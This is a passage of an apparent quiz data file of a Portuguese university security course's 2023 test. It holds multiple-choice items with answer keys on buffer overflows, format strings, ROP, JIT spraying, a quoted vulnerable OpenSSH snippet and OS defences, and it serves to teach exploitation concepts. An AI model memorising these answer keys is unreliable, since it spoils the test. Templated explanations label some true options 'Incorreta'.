      'A chave assinala D: CFI verifica transferências de controlo, sobretudo indiretas, não apenas chamadas diretas de system calls. Há imprecisões adicionais: PIE permite relocalizar a imagem, não aleatoriza necessariamente posições relativas internas; tagging verifica etiquetas de regiões e pode não detetar overflow dentro da mesma região. Compara o objetivo real de cada defesa.',
    reasoning:
      'A chave assinala D: CFI verifica transferências de controlo, sobretudo indiretas, não apenas chamadas diretas de system calls. Há imprecisões adicionais: PIE permite relocalizar a imagem, não aleatoriza necessariamente posições relativas internas; tagging verifica etiquetas de regiões e pode não detetar overflow dentro da mesma região. Compara o objetivo real de cada defesa.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'self',
      checklist: [
        'A chave assinala D: CFI verifica transferências de controlo, sobretudo indiretas, não apenas chamadas diretas de system calls. Há imprecisões adicionais: PIE permite relocalizar a imagem, não aleatoriza necessariamente posições relativas internas; tagging verifica etiquetas de regiões e pode não detetar overflow dentro da mesma região. Compara o objetivo real de cada defesa.',
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q2-2',
    title: 'Combinar overflow e format string (2.2)',
    source: 'Teste 1, 15/11/2023',
    topic: 'software',
    prompt:
      'In the buffer overflow (BO) and the format strings (FS) labs, we have seen how to read and write data in the stack. Assume that we have a large BO that overwrites bytes up to the stack frame of the calling function, followed by a FS vulnerability. Mark one or all as true.',
    solution: '**D.** All the other options.',
    reasoning:
      'Uma fuga de informação fornece endereços ou o canário para uma tentativa posterior; o overflow permite colocar ponteiros que a format string depois desreferencia. A combinação das duas primitivas supera limitações de cada uma isolada, nas condições do laboratório.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'We can exploit the FS to find the address of the local buffer and then exploit the BO to execute shellcode.',
          correct: false,
          explanation:
            'Incorreta. Uma fuga de informação fornece endereços ou o canário para uma tentativa posterior; o overflow permite colocar ponteiros que a format string depois desreferencia. A combinação das duas primitivas supera limitações de cada uma isolada, nas condições do laboratório.',
        },
        {
          text: 'We can exploit the FS to read the stack canary and then exploit the BO to overwrite the current function’s return address.',
          correct: false,
          explanation:
            'Incorreta. Uma fuga de informação fornece endereços ou o canário para uma tentativa posterior; o overflow permite colocar ponteiros que a format string depois desreferencia. A combinação das duas primitivas supera limitações de cada uma isolada, nas condições do laboratório.',
        },
        {
          text: 'We can exploit the BO to write an arbitrary address to the stack and then exploit the FS to read the value stored in that address.',
          correct: false,
          explanation:
            'Incorreta. Uma fuga de informação fornece endereços ou o canário para uma tentativa posterior; o overflow permite colocar ponteiros que a format string depois desreferencia. A combinação das duas primitivas supera limitações de cada uma isolada, nas condições do laboratório.',
        },
        {
          text: 'All the other options.',
          correct: true,
          explanation:
            'Correta. Uma fuga de informação fornece endereços ou o canário para uma tentativa posterior; o overflow permite colocar ponteiros que a format string depois desreferencia. A combinação das duas primitivas supera limitações de cada uma isolada, nas condições do laboratório.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q2-3',
    title: 'NOP sled (2.3)',
    source: 'Teste 1, 15/11/2023',
    topic: 'software',
    prompt:
      'In the buffer overflow lab, we overwrote the buffer with a malicious payload, leading to the execution of shellcode. In the used script, part of the payload was filled with 0x90, the bytecode representation of the NOP instruction. Its purpose is to spend CPU cycles, while:',
    solution:
      '**B.** Increasing the program counter but not changing any memory or register.',
    reasoning:
      'NOP avança o contador de programa sem alterar os restantes registos ou memória. Uma sequência de NOP permite que vários endereços de entrada conduzam ao shellcode.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Clearing the %ebp register.',
          correct: false,
          explanation:
            'Incorreta. NOP avança o contador de programa sem alterar os restantes registos ou memória. Uma sequência de NOP permite que vários endereços de entrada conduzam ao shellcode.',
        },
        {
          text: 'Increasing the program counter but not changing any memory or register.',
          correct: true,
          explanation:
            'Correta. NOP avança o contador de programa sem alterar os restantes registos ou memória. Uma sequência de NOP permite que vários endereços de entrada conduzam ao shellcode.',
        },
        {
          text: 'Counting how many times NOP was executed and storing it in a register.',
          correct: false,
          explanation:
            'Incorreta. NOP avança o contador de programa sem alterar os restantes registos ou memória. Uma sequência de NOP permite que vários endereços de entrada conduzam ao shellcode.',
        },
        {
          text: 'None of the other options.',
          correct: false,
          explanation:
            'Incorreta. NOP avança o contador de programa sem alterar os restantes registos ou memória. Uma sequência de NOP permite que vários endereços de entrada conduzam ao shellcode.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q2-4',
    title: 'Camada de DEP (2.4)',
    source: 'Teste 1, 15/11/2023',
    topic: 'software',
    prompt:
      'Data Execution Prevention, also called W^X, is a defense at the layer of:',
    solution: '**C.** The operating system.',
    reasoning:
      'O sistema operativo configura permissões de páginas, com suporte de hardware como o bit NX, para impedir execução de memória marcada como dados. A política W^X evita páginas simultaneamente graváveis e executáveis.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'The running application.',
          correct: false,
          explanation:
            'Incorreta. O sistema operativo configura permissões de páginas, com suporte de hardware como o bit NX, para impedir execução de memória marcada como dados. A política W^X evita páginas simultaneamente graváveis e executáveis.',
        },
        {
          text: 'The programming language.',
          correct: false,
          explanation:
            'Incorreta. O sistema operativo configura permissões de páginas, com suporte de hardware como o bit NX, para impedir execução de memória marcada como dados. A política W^X evita páginas simultaneamente graváveis e executáveis.',
        },
        {
          text: 'The operating system.',
          correct: true,
          explanation:
            'Correta. O sistema operativo configura permissões de páginas, com suporte de hardware como o bit NX, para impedir execução de memória marcada como dados. A política W^X evita páginas simultaneamente graváveis e executáveis.',
        },
        {
          text: 'The hypervisor hardware.',
          correct: false,
          explanation:
            'Incorreta. O sistema operativo configura permissões de páginas, com suporte de hardware como o bit NX, para impedir execução de memória marcada como dados. A política W^X evita páginas simultaneamente graváveis e executáveis.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q2-5',
    title: 'Posição do canário (2.5)',
    source: 'Teste 1, 15/11/2023',
    topic: 'software',
    prompt:
      'If the stack grows from high to low addresses, a stack canary is usually placed:',
    solution: '**C.** Immediately below the return address.',
    reasoning:
      'A chave C usa abaixo no sentido de endereços menores: o canário fica entre os buffers locais e os dados de controlo. Pode existir um frame pointer guardado entre o canário e o retorno, pelo que immediately é uma simplificação do desenho.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Immediately above the return address.',
          correct: false,
          explanation:
            'Incorreta. A chave C usa abaixo no sentido de endereços menores: o canário fica entre os buffers locais e os dados de controlo. Pode existir um frame pointer guardado entre o canário e o retorno, pelo que immediately é uma simplificação do desenho.',
        },
        {
          text: 'It is a global variable, not stored in the stack.',
          correct: false,
          explanation:
            'Incorreta. A chave C usa abaixo no sentido de endereços menores: o canário fica entre os buffers locais e os dados de controlo. Pode existir um frame pointer guardado entre o canário e o retorno, pelo que immediately é uma simplificação do desenho.',
        },
        {
          text: 'Immediately below the return address.',
          correct: true,
          explanation:
            'Correta. A chave C usa abaixo no sentido de endereços menores: o canário fica entre os buffers locais e os dados de controlo. Pode existir um frame pointer guardado entre o canário e o retorno, pelo que immediately é uma simplificação do desenho.',
        },
        {
          text: 'Immediately below the local variables.',
          correct: false,
          explanation:
            'Incorreta. A chave C usa abaixo no sentido de endereços menores: o canário fica entre os buffers locais e os dados de controlo. Pode existir um frame pointer guardado entre o canário e o retorno, pelo que immediately é uma simplificação do desenho.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q2-6',
    title: 'JIT spraying (2.6)',
    source: 'Teste 1, 15/11/2023',
    topic: 'software',
    prompt: 'Why is a JIT spraying attack particularly effective?',
    solution:
      '**B.** Because the JIT compiler relaxes Write Or Execute restrictions and an attacker can inject multiple copies of the shellcode.',
    reasoning:
      'O JIT precisa de produzir código que acaba executável. Um atacante influencia os bytes gerados e replica esse conteúdo. Isto não desativa necessariamente ASLR nem implica ausência de proteção de stack; um JIT moderno pode alternar permissões em vez de manter páginas RWX.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Because the JIT compiler disables address randomisation and an attacker can predict the addresses of the injected shellcode.',
          correct: false,
          explanation:
            'Incorreta. O JIT precisa de produzir código que acaba executável. Um atacante influencia os bytes gerados e replica esse conteúdo. Isto não desativa necessariamente ASLR nem implica ausência de proteção de stack; um JIT moderno pode alternar permissões em vez de manter páginas RWX.',
        },
        {
          text: 'Because the JIT compiler relaxes Write Or Execute restrictions and an attacker can inject multiple copies of the shellcode.',
          correct: true,
          explanation:
            'Correta. O JIT precisa de produzir código que acaba executável. Um atacante influencia os bytes gerados e replica esse conteúdo. Isto não desativa necessariamente ASLR nem implica ausência de proteção de stack; um JIT moderno pode alternar permissões em vez de manter páginas RWX.',
        },
        {
          text: 'Because an attacker can reuse code generated “just-in-time” to build a shellcode and “spray” the memory to make it executable.',
          correct: false,
          explanation:
            'Incorreta. O JIT precisa de produzir código que acaba executável. Um atacante influencia os bytes gerados e replica esse conteúdo. Isto não desativa necessariamente ASLR nem implica ausência de proteção de stack; um JIT moderno pode alternar permissões em vez de manter páginas RWX.',
        },
        {
          text: 'Because the code is compiled “on-the-fly” with no stack protections or run-time instrumentation.',
          correct: false,
          explanation:
            'Incorreta. O JIT precisa de produzir código que acaba executável. Um atacante influencia os bytes gerados e replica esse conteúdo. Isto não desativa necessariamente ASLR nem implica ausência de proteção de stack; um JIT moderno pode alternar permissões em vez de manter páginas RWX.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q2-7',
    title: 'Primitivas de printf (2.7)',
    source: 'Teste 1, 15/11/2023',
    topic: 'software',
    prompt:
      'Recall the format strings lab and consider a program with a simple printf call and the format string controlled by user input. Select the achievable exploit or mark all other options.',
    solution: '**B.** All of the other options.',
    reasoning:
      'No modelo do laboratório, conversões como %x leem palavras usadas como argumentos e %n escreve através de um ponteiro. Com um endereço controlado, a escrita não fica limitada à stack. A acessibilidade concreta depende da arquitetura e do layout.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Knowing the values of other parameters of the calling function.',
          correct: false,
          explanation:
            'Incorreta. No modelo do laboratório, conversões como %x leem palavras usadas como argumentos e %n escreve através de um ponteiro. Com um endereço controlado, a escrita não fica limitada à stack. A acessibilidade concreta depende da arquitetura e do layout.',
        },
        {
          text: 'All of the other options.',
          correct: true,
          explanation:
            'Correta. No modelo do laboratório, conversões como %x leem palavras usadas como argumentos e %n escreve através de um ponteiro. Com um endereço controlado, a escrita não fica limitada à stack. A acessibilidade concreta depende da arquitetura e do layout.',
        },
        {
          text: 'Modifying the value of a program variable, possibly not in the stack.',
          correct: false,
          explanation:
            'Incorreta. No modelo do laboratório, conversões como %x leem palavras usadas como argumentos e %n escreve através de um ponteiro. Com um endereço controlado, a escrita não fica limitada à stack. A acessibilidade concreta depende da arquitetura e do layout.',
        },
        {
          text: 'Knowing any value in the stack stored before the format string.',
          correct: false,
          explanation:
            'Incorreta. No modelo do laboratório, conversões como %x leem palavras usadas como argumentos e %n escreve através de um ponteiro. Com um endereço controlado, a escrita não fica limitada à stack. A acessibilidade concreta depende da arquitetura e do layout.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q2-8',
    title: 'OpenSSH e heap overflow (2.8)',
    source: 'Teste 1, 15/11/2023',
    topic: 'software',
    prompt:
      'This code introduced a critical vulnerability in openSSH. An attacker controlling nresp can cause a memory management problem because it can trigger:\n\n```c\nnresp = packet_get_int();\nif (nresp > 0) {\n  response = xmalloc(nresp * sizeof(char *));\n  for (i = 0; i < nresp; i++)\n    response[i] = packet_get_string(NULL);\n}\n```',
    solution:
      '**B.** An integer overflow and a subsequent heap buffer overflow.',
    reasoning:
      'A multiplicação usada no tamanho pode fazer wrap-around, deixando uma alocação menor que as nresp posições escritas. O bloco de xmalloc está na heap; não foi libertado antes do uso.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'An integer overflow and a subsequent stack buffer overflow.',
          correct: false,
          explanation:
            'Incorreta. A multiplicação usada no tamanho pode fazer wrap-around, deixando uma alocação menor que as nresp posições escritas. O bloco de xmalloc está na heap; não foi libertado antes do uso.',
        },
        {
          text: 'An integer overflow and a subsequent heap buffer overflow.',
          correct: true,
          explanation:
            'Correta. A multiplicação usada no tamanho pode fazer wrap-around, deixando uma alocação menor que as nresp posições escritas. O bloco de xmalloc está na heap; não foi libertado antes do uso.',
        },
        {
          text: 'An integer overflow and a subsequent use after free.',
          correct: false,
          explanation:
            'Incorreta. A multiplicação usada no tamanho pode fazer wrap-around, deixando uma alocação menor que as nresp posições escritas. O bloco de xmalloc está na heap; não foi libertado antes do uso.',
        },
        {
          text: 'An heap overflow and a subsequent integer buffer overflow.',
          correct: false,
          explanation:
            'Incorreta. A multiplicação usada no tamanho pode fazer wrap-around, deixando uma alocação menor que as nresp posições escritas. O bloco de xmalloc está na heap; não foi libertado antes do uso.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q2-9',
    title: 'Overflow de um byte (2.9)',
    source: 'Teste 1, 15/11/2023',
    topic: 'software',
    prompt:
      'In documented exploits, how many bytes of an overflow were needed to be successful?',
    solution: '**C.** One byte can be enough.',
    reasoning:
      'Alterar um único byte pode modificar um ponteiro ou frame pointer de forma suficiente para desviar acessos ou controlo. Não é necessário substituir todos os bytes de um endereço nem injetar shellcode.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Not less than 8, to overwrite an address.',
          correct: false,
          explanation:
            'Incorreta. Alterar um único byte pode modificar um ponteiro ou frame pointer de forma suficiente para desviar acessos ou controlo. Não é necessário substituir todos os bytes de um endereço nem injetar shellcode.',
        },
        {
          text: 'Not less than the size of the shellcode.',
          correct: false,
          explanation:
            'Incorreta. Alterar um único byte pode modificar um ponteiro ou frame pointer de forma suficiente para desviar acessos ou controlo. Não é necessário substituir todos os bytes de um endereço nem injetar shellcode.',
        },
        {
          text: 'One byte can be enough.',
          correct: true,
          explanation:
            'Correta. Alterar um único byte pode modificar um ponteiro ou frame pointer de forma suficiente para desviar acessos ou controlo. Não é necessário substituir todos os bytes de um endereço nem injetar shellcode.',
        },
        {
          text: 'Not less than 4, to overwrite an address.',
          correct: false,
          explanation:
            'Incorreta. Alterar um único byte pode modificar um ponteiro ou frame pointer de forma suficiente para desviar acessos ou controlo. Não é necessário substituir todos os bytes de um endereço nem injetar shellcode.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q2-10',
    title: 'Argumentos em ROP (2.10)',
    source: 'Teste 1, 15/11/2023',
    topic: 'software',
    prompt:
      'Why is it more complicated to simulate the sequential call to multiple functions with parameters in a return-oriented programming attack? Because:',
    solution:
      '**A.** The caller to each called function does not clean the passed parameters from the stack.',
    reasoning:
      'Na convenção cdecl do laboratório, é o caller que remove argumentos. Numa cadeia de ret não existe o caller normal a executar essa limpeza; é necessário um gadget que ajuste a stack antes da próxima função.',
    explanation: '/cadeiras/fsi/programacao-defensiva/#outros-erros-de-memória',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'The caller to each called function does not clean the passed parameters from the stack.',
          correct: true,
          explanation:
            'Correta. Na convenção cdecl do laboratório, é o caller que remove argumentos. Numa cadeia de ret não existe o caller normal a executar essa limpeza; é necessário um gadget que ajuste a stack antes da próxima função.',
        },
        {
          text: 'We are writing over the stack frames of the calling functions.',
          correct: false,
          explanation:
            'Incorreta. Na convenção cdecl do laboratório, é o caller que remove argumentos. Numa cadeia de ret não existe o caller normal a executar essa limpeza; é necessário um gadget que ajuste a stack antes da próxima função.',
        },
        {
          text: 'We can only call functions with arguments already present in the original stack.',
          correct: false,
          explanation:
            'Incorreta. Na convenção cdecl do laboratório, é o caller que remove argumentos. Numa cadeia de ret não existe o caller normal a executar essa limpeza; é necessário um gadget que ajuste a stack antes da próxima função.',
        },
        {
          text: 'Each called function does not clean its parameters from the stack as it should.',
          correct: false,
          explanation:
            'Incorreta. Na convenção cdecl do laboratório, é o caller que remove argumentos. Numa cadeia de ret não existe o caller normal a executar essa limpeza; é necessário um gadget que ajuste a stack antes da próxima função.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q3-1',
    title: 'Limites da virtualização (3.1)',
    source: 'Teste 1, 15/11/2023',
    topic: 'sistemas',
    prompt:
      'Virtualisation is a common security mechanism. Which sentence is not true?',
    solution:
      '**D.** Hardware support ensures indistinguishable behavior for virtualised programs.',
    reasoning:
      'Suporte de hardware reduz overhead, mas não garante comportamento indistinguível. Temporização, dispositivos e falhas da camada de virtualização podem revelar ou comprometer a VM.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Hardware support improves performance of virtualised programs.',
          correct: false,
          explanation:
            'Incorreta. Suporte de hardware reduz overhead, mas não garante comportamento indistinguível. Temporização, dispositivos e falhas da camada de virtualização podem revelar ou comprometer a VM.',
        },
        {
          text: 'Malware can detect that it is running in a virtualised environment.',
          correct: false,
          explanation:
            'Incorreta. Suporte de hardware reduz overhead, mas não garante comportamento indistinguível. Temporização, dispositivos e falhas da camada de virtualização podem revelar ou comprometer a VM.',
        },
        {
          text: 'Malware may exploit the virtualisation layer to remain undetected.',
          correct: false,
          explanation:
            'Incorreta. Suporte de hardware reduz overhead, mas não garante comportamento indistinguível. Temporização, dispositivos e falhas da camada de virtualização podem revelar ou comprometer a VM.',
        },
        {
          text: 'Hardware support ensures indistinguishable behavior for virtualised programs.',
          correct: true,
          explanation:
            'Correta. Suporte de hardware reduz overhead, mas não garante comportamento indistinguível. Temporização, dispositivos e falhas da camada de virtualização podem revelar ou comprometer a VM.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q3-2',
    title: 'UID ao executar (3.2)',
    source: 'Teste 1, 15/11/2023',
    topic: 'sistemas',
    prompt:
      'An important detail of the UNIX file permissions is the User ID (UID) of a process. A process is launched with the UID:',
    solution:
      '**A.** Of the user who launched it, unless the setuid bit is set to 1.',
    reasoning:
      'A refere-se ao EUID: por omissão mantém a identidade de quem invoca; num executável setuid, passa a ser a do proprietário. RUID identifica o invocador. Setuid não significa root se o proprietário não for root.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Of the user who launched it, unless the setuid bit is set to 1.',
          correct: true,
          explanation:
            'Correta. A refere-se ao EUID: por omissão mantém a identidade de quem invoca; num executável setuid, passa a ser a do proprietário. RUID identifica o invocador. Setuid não significa root se o proprietário não for root.',
        },
        {
          text: 'Of the owner, unless that user is root.',
          correct: false,
          explanation:
            'Incorreta. A refere-se ao EUID: por omissão mantém a identidade de quem invoca; num executável setuid, passa a ser a do proprietário. RUID identifica o invocador. Setuid não significa root se o proprietário não for root.',
        },
        {
          text: 'Of the owner, unless the setuid bit is set to 1.',
          correct: false,
          explanation:
            'Incorreta. A refere-se ao EUID: por omissão mantém a identidade de quem invoca; num executável setuid, passa a ser a do proprietário. RUID identifica o invocador. Setuid não significa root se o proprietário não for root.',
        },
        {
          text: 'Of the root user, if setuid bit is set to 1.',
          correct: false,
          explanation:
            'Incorreta. A refere-se ao EUID: por omissão mantém a identidade de quem invoca; num executável setuid, passa a ser a do proprietário. RUID identifica o invocador. Setuid não significa root se o proprietário não for root.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q3-3',
    title: 'Monitor de referência (3.3)',
    source: 'Teste 1, 15/11/2023',
    topic: 'sistemas',
    prompt:
      'A critical component of an Operating System (OS) is its reference monitor, which controls process invocations to system calls. Which of the following statements is not true?',
    solution:
      '**A.** There should be a large number of system calls, with the most sharing of mechanisms.',
    reasoning:
      'Economia de mecanismos e least common mechanism favorecem uma interface pequena e verificável. Mediação completa exige não deixar processos executar sem controlo se o monitor falhar.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'There should be a large number of system calls, with the most sharing of mechanisms.',
          correct: true,
          explanation:
            'Correta. Economia de mecanismos e least common mechanism favorecem uma interface pequena e verificável. Mediação completa exige não deixar processos executar sem controlo se o monitor falhar.',
        },
        {
          text: 'If the reference monitor crashes, all monitored processes have to be killed.',
          correct: false,
          explanation:
            'Incorreta. Economia de mecanismos e least common mechanism favorecem uma interface pequena e verificável. Mediação completa exige não deixar processos executar sem controlo se o monitor falhar.',
        },
        {
          text: 'The ptrace system call offers a possible way to implement a reference monitor.',
          correct: false,
          explanation:
            'Incorreta. Economia de mecanismos e least common mechanism favorecem uma interface pequena e verificável. Mediação completa exige não deixar processos executar sem controlo se o monitor falhar.',
        },
        {
          text: 'The design of the reference monitor shall be simpler to validate than that of the OS.',
          correct: false,
          explanation:
            'Incorreta. Economia de mecanismos e least common mechanism favorecem uma interface pequena e verificável. Mediação completa exige não deixar processos executar sem controlo se o monitor falhar.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q3-4',
    title: 'LD_PRELOAD e símbolos (3.4)',
    source: 'Teste 1, 15/11/2023',
    topic: 'sistemas',
    prompt:
      'Recall the Linux Environment CTF. For the following program, which functions could be overridden using the LD_PRELOAD environment variable?\n\n```c\n#include <stdlib.h>\n#include <stdio.h>\nchar *test_heap() {\n  char *buf = (char *) malloc(10);\n  fgets(buf, 9, stdin);\n  return buf;\n}\nint test_sum() { return 2 * 2; }\nvoid my_puts(char *str) { printf("%s\\n", str); }\nint main() {\n  puts("Hello!");\n  printf("%d\\n", test_sum());\n  my_puts(test_heap());\n  return 0;\n}\n```',
    solution: '**B.** printf, fgets, malloc',
    reasoning:
      'printf, fgets e malloc são símbolos externos da biblioteca dinâmica, sujeitos a interposição neste modelo. As outras listas incluem funções definidas no próprio executável. puts também pode ser interposto, mas a opção que o contém inclui my_puts. O loader restringe LD_PRELOAD em execução privilegiada.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'test_heap, test_sum, main',
          correct: false,
          explanation:
            'Incorreta. printf, fgets e malloc são símbolos externos da biblioteca dinâmica, sujeitos a interposição neste modelo. As outras listas incluem funções definidas no próprio executável. puts também pode ser interposto, mas a opção que o contém inclui my_puts. O loader restringe LD_PRELOAD em execução privilegiada.',
        },
        {
          text: 'printf, fgets, malloc',
          correct: true,
          explanation:
            'Correta. printf, fgets e malloc são símbolos externos da biblioteca dinâmica, sujeitos a interposição neste modelo. As outras listas incluem funções definidas no próprio executável. puts também pode ser interposto, mas a opção que o contém inclui my_puts. O loader restringe LD_PRELOAD em execução privilegiada.',
        },
        {
          text: 'puts, printf, my_puts',
          correct: false,
          explanation:
            'Incorreta. printf, fgets e malloc são símbolos externos da biblioteca dinâmica, sujeitos a interposição neste modelo. As outras listas incluem funções definidas no próprio executável. puts também pode ser interposto, mas a opção que o contém inclui my_puts. O loader restringe LD_PRELOAD em execução privilegiada.',
        },
        {
          text: 'test_heap, test_sum, my_puts',
          correct: false,
          explanation:
            'Incorreta. printf, fgets e malloc são símbolos externos da biblioteca dinâmica, sujeitos a interposição neste modelo. As outras listas incluem funções definidas no próprio executável. puts também pode ser interposto, mas a opção que o contém inclui my_puts. O loader restringe LD_PRELOAD em execução privilegiada.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q3-5',
    title: 'KPTI (3.5)',
    source: 'Teste 1, 15/11/2023',
    topic: 'sistemas',
    prompt:
      'For efficiency reasons, the address space of the Linux kernel is not completely independent from that of user processes due to kernel mapping. Which of the following is correct?',
    solution:
      '**B.** Kernel Page-Table Isolation keeps a minimal kernel memory mapping for system calls into the memory space of each process.',
    reasoning:
      'KPTI separa as tabelas usadas em modo utilizador das do kernel, conservando apenas o necessário para entrar e sair do kernel. Um mapeamento não dá a user mode permissão para escrever no kernel.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'Part of the kernel memory space is mapped differently across different user processes.',
          correct: false,
          explanation:
            'Incorreta. KPTI separa as tabelas usadas em modo utilizador das do kernel, conservando apenas o necessário para entrar e sair do kernel. Um mapeamento não dá a user mode permissão para escrever no kernel.',
        },
        {
          text: 'Kernel Page-Table Isolation keeps a minimal kernel memory mapping for system calls into the memory space of each process.',
          correct: true,
          explanation:
            'Correta. KPTI separa as tabelas usadas em modo utilizador das do kernel, conservando apenas o necessário para entrar e sair do kernel. Um mapeamento não dá a user mode permissão para escrever no kernel.',
        },
        {
          text: 'Part of the kernel memory space is mapped into the memory space of each process, allowing it to write to mapped kernel memory.',
          correct: false,
          explanation:
            'Incorreta. KPTI separa as tabelas usadas em modo utilizador das do kernel, conservando apenas o necessário para entrar e sair do kernel. Um mapeamento não dá a user mode permissão para escrever no kernel.',
        },
        {
          text: 'Part of each user process’s memory is mapped into the kernel memory space, to pass parameters to system calls.',
          correct: false,
          explanation:
            'Incorreta. KPTI separa as tabelas usadas em modo utilizador das do kernel, conservando apenas o necessário para entrar e sair do kernel. Um mapeamento não dá a user mode permissão para escrever no kernel.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q3-6',
    title: 'TPM e arranque (3.6)',
    source: 'Teste 1, 15/11/2023',
    topic: 'sistemas',
    prompt:
      'Which is not an important protection to ensure that an OS is secure?',
    solution:
      '**C.** A Trusted Platform Module ensures that the kernel is digitally signed by root.',
    reasoning:
      'A chave marca C: TPM guarda medições e protege chaves, não garante assinatura pelo utilizador root. Secure Boot valida componentes segundo chaves configuradas. As restantes formulações são simplificações históricas: cifragem de hibernação protege dados persistidos, e apagar RAM procura reduzir remanência.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'The OS hibernation files stored on disk shall always be encrypted.',
          correct: false,
          explanation:
            'Incorreta. A chave marca C: TPM guarda medições e protege chaves, não garante assinatura pelo utilizador root. Secure Boot valida componentes segundo chaves configuradas. As restantes formulações são simplificações históricas: cifragem de hibernação protege dados persistidos, e apagar RAM procura reduzir remanência.',
        },
        {
          text: 'OS virtual page tables stored in RAM memory shall be cleared when the OS shuts down.',
          correct: false,
          explanation:
            'Incorreta. A chave marca C: TPM guarda medições e protege chaves, não garante assinatura pelo utilizador root. Secure Boot valida componentes segundo chaves configuradas. As restantes formulações são simplificações históricas: cifragem de hibernação protege dados persistidos, e apagar RAM procura reduzir remanência.',
        },
        {
          text: 'A Trusted Platform Module ensures that the kernel is digitally signed by root.',
          correct: true,
          explanation:
            'Correta. A chave marca C: TPM guarda medições e protege chaves, não garante assinatura pelo utilizador root. Secure Boot valida componentes segundo chaves configuradas. As restantes formulações são simplificações históricas: cifragem de hibernação protege dados persistidos, e apagar RAM procura reduzir remanência.',
        },
        {
          text: 'UEFI Secure Boot ensures that the firmware is digitally signed by the manufacturer.',
          correct: false,
          explanation:
            'Incorreta. A chave marca C: TPM guarda medições e protege chaves, não garante assinatura pelo utilizador root. Secure Boot valida componentes segundo chaves configuradas. As restantes formulações são simplificações históricas: cifragem de hibernação protege dados persistidos, e apagar RAM procura reduzir remanência.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q3-7',
    title: 'Ambiente herdado (3.7)',
    source: 'Teste 1, 15/11/2023',
    topic: 'sistemas',
    prompt:
      'In the environment variable and setuid program lab, we have experimented with environment variables and processes. Which of the following sentences is true?',
    solution:
      '**D.** When the shell forks a child process, it passes on its environment, but it may exclude some critical variables.',
    reasoning:
      'fork copia o ambiente do processo. A shell e o loader podem filtrar variáveis sensíveis, sobretudo em contextos privilegiados. execve usa o envp fornecido e não invoca automaticamente uma shell.',
    explanation: '/cadeiras/fsi/sistemas-seguros/#princípios-de-construção',
    answer: {
      kind: 'choice',
      options: [
        {
          text: 'When a process forks a child process, it passes on its environment, excluding variables defined by the current user.',
          correct: false,
          explanation:
            'Incorreta. fork copia o ambiente do processo. A shell e o loader podem filtrar variáveis sensíveis, sobretudo em contextos privilegiados. execve usa o envp fornecido e não invoca automaticamente uma shell.',
        },
        {
          text: 'The execve function always calls a shell function within a program with the program’s environment.',
          correct: false,
          explanation:
            'Incorreta. fork copia o ambiente do processo. A shell e o loader podem filtrar variáveis sensíveis, sobretudo em contextos privilegiados. execve usa o envp fornecido e não invoca automaticamente uma shell.',
        },
        {
          text: 'If the shell is launched inside a process, it sets its privilege to that of the process’s owner.',
          correct: false,
          explanation:
            'Incorreta. fork copia o ambiente do processo. A shell e o loader podem filtrar variáveis sensíveis, sobretudo em contextos privilegiados. execve usa o envp fornecido e não invoca automaticamente uma shell.',
        },
        {
          text: 'When the shell forks a child process, it passes on its environment, but it may exclude some critical variables.',
          correct: true,
          explanation:
            'Correta. fork copia o ambiente do processo. A shell e o loader podem filtrar variáveis sensíveis, sobretudo em contextos privilegiados. execve usa o envp fornecido e não invoca automaticamente uma shell.',
        },
      ],
    },
  },
  {
    id: 'fsi-mt1-2023-11-15-q3-8',
    title: 'Princípios de construção (3.8)',
    source: 'Teste 1, 15/11/2023',
    topic: 'sistemas',
    prompt:
      'Which is not a systems security principle that we have studied in the classes?',
